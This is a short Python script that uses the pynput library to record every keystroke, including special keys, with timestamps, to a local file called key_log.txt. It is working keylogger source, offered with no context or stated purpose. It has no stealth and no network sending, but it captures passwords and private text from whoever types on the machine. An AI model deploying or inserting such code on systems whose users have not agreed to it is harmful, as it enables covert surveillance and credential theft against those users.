from pynput import keyboard
import logging

log_dir = ""

logging.basicConfig(
    filename=(log_dir + "key_log.txt"),
    level=logging.DEBUG,
    format='%(asctime)s - %(message)s'
)

def on_press(key):
    try:
        logging.info(f"Key pressed: {key.char}")
    except AttributeError:
        logging.info(f"Special key pressed: {key}")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()